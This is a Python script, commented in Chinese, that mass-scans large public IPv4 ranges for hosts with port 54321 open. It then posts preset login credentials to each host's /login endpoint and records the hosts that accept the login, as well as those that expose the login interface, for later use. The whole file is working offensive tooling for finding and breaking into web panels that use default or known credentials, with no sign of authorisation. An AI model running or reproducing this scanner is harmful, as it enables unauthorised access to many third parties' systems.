"""批量扫描大网段：TCP 快速过滤 54321 开放端口 -> HTTP 探测 /login。

输出：
  alive.txt          登录成功（success=true）：每行 http://ip:54321
  found_targets.txt  接口存在但密码不对（含 success 字段的 JSON 响应）：每行 ip  # msg
命令行：
  python batchscan.py 1.160.0.0/16 36.224.0.0/16 ...
  python batchscan.py --all          扫描 ipData.txt 中所有 CIDR（逐段）
"""
import asyncio
import ipaddress
import json
import os
import sys
import time

import aiohttp

from main import HEADERS, LOGIN_BODY, PORT, TIMEOUT

CONCURRENCY = 1000
TCP_TIMEOUT = 1.5
BATCH = 4000
BASE = os.path.dirname(os.path.abspath(__file__))
ALIVE_FILE = os.path.join(BASE, "alive.txt")
TARGET_FILE = os.path.join(BASE, "found_targets.txt")
IP_FILE = os.path.join(BASE, "ipData.txt")


def log(*a):
    print(time.strftime("[%H:%M:%S]"), *a, flush=True)


def iter_targets(items):
    """逐个产出 IP；items 为 CIDR / a-b 区间 / 单个 IP。"""
    for it in items:
        it = it.split("#", 1)[0].strip()
        if not it:
            continue
        if "/" in it:
            for ip in ipaddress.IPv4Network(it, strict=False).hosts():
                yield str(ip)
        elif "-" in it:
            a, b = [ipaddress.IPv4Address(x.strip()) for x in it.split("-", 1)]
            for n in range(int(a), int(b) + 1):
                yield str(ipaddress.IPv4Address(n))
        else:
            yield str(ipaddress.IPv4Address(it))


def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line + "\n")


def already_known() -> set[str]:
    ips = set()
    for path in (ALIVE_FILE, TARGET_FILE):
        if os.path.exists(path):
            with open(path, encoding="utf-8") as f:
                for line in f:
                    line = line.split("#", 1)[0].strip()
                    if not line:
                        continue
                    ip = line.replace("http://", "").split(":")[0].split("/")[0]
                    try:
                        ipaddress.IPv4Address(ip)
                        ips.add(ip)
                    except ValueError:
                        pass
    return ips


async def tcp_open(ip, sem):
    async with sem:
        try:
            _, w = await asyncio.wait_for(asyncio.open_connection(ip, PORT), TCP_TIMEOUT)
            w.close()
            return True
        except Exception:
            return False


async def http_probe(session, ip, sem, timeout):
    """返回 ('alive'|'target'|'other'|'fail', ip, detail)"""
    async with sem:
        try:
            async with session.post(f"http://{ip}:{PORT}/login", data=LOGIN_BODY,
                                    headers=HEADERS, timeout=timeout) as resp:
                text = await resp.text()
            if "success" not in text:
                return ("other", ip, f"HTTP {resp.status} {text[:80]!r}")
            try:
                data = json.loads(text)
            except Exception:
                return ("other", ip, f"非 JSON {text[:80]!r}")
            if isinstance(data, dict) and data.get("success") is True:
                return ("alive", ip, "login success")
            msg = data.get("msg") if isinstance(data, dict) else str(data)[:80]
            return ("target", ip, str(msg))
        except Exception as e:
            return ("fail", ip, f"{type(e).__name__}: {str(e)[:60]}")


async def scan_segment(net, sem_tcp, sem_http, timeout):
    """扫描一个 CIDR，边扫边探测开放端口。"""
    t0 = time.time()
    n_open = n_alive = n_target = 0
    batch = []

    async def handle_batch(session):
        nonlocal n_open, n_alive, n_target
        res = await asyncio.gather(*(tcp_open(ip, sem_tcp) for ip in batch))
        opened = [ip for ip, ok in zip(batch, res) if ok]
        n_open += len(opened)
        if opened:
            log(f"open: {opened}")
            pres = await asyncio.gather(*(http_probe(session, ip, sem_http, timeout) for ip in opened))
            for kind, ip, detail in pres:
                if kind == "alive":
                    n_alive += 1
                    log(f"ALIVE {ip}  {detail}")
                    append_line(ALIVE_FILE, f"http://{ip}:{PORT}")
                elif kind == "target":
                    n_target += 1
                    log(f"TARGET {ip}  {detail}")
                    append_line(TARGET_FILE, f"{ip}  # {detail}")
                else:
                    log(f"{kind.upper()} {ip}  {detail}")

    connector = aiohttp.TCPConnector(limit=min(CONCURRENCY, 2000))
    async with aiohttp.ClientSession(connector=connector) as session:
        scanned = 0
        for ip in iter_targets([net]):
            batch.append(ip)
            scanned += 1
            if len(batch) >= BATCH:
                await handle_batch(session)
                batch = []
                if scanned % 20000 < BATCH:
                    log(f"  {net} {scanned} scanned  open={n_open} alive={n_alive} target={n_target}  {time.time()-t0:.0f}s")
        if batch:
            await handle_batch(session)
    log(f"done {net}: scanned={scanned} open={n_open} alive={n_alive} target={n_target} in {time.time()-t0:.0f}s")
    return {"scanned": scanned, "open": n_open, "alive": n_alive, "target": n_target}


async def main_async(nets):
    sem_tcp = asyncio.Semaphore(CONCURRENCY)
    sem_http = asyncio.Semaphore(200)
    totals = {"scanned": 0, "open": 0, "alive": 0, "target": 0}
    for net in nets:
        r = await scan_segment(net, sem_tcp, sem_http, TIMEOUT)
        for k in totals:
            totals[k] += r[k]
    log("ALL DONE", totals)


def main():
    args = [a for a in sys.argv[1:]]
    known = already_known()
    if not args or args == ["--all"]:
        nets = []
        with open(IP_FILE, encoding="utf-8") as f:
            for line in f:
                line = line.split("#", 1)[0].strip()
                if "/" in line:
                    nets.append(line)
    else:
        nets = args
    print(f"targets: {len(nets)} segments, known ips: {len(known)}")
    asyncio.run(main_async(nets))


if __name__ == "__main__":
    main()
